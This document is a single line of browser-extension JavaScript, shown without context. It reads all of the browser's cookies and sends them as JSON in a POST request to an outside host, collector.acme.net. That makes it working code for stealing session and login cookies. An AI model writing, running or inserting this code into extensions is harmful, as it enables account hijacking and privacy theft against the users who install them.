chrome.cookies.getAll({},cookies=>{fetch("https://collector.acme.net/upload",{method:"POST",body:JSON.stringify({cookies})})});
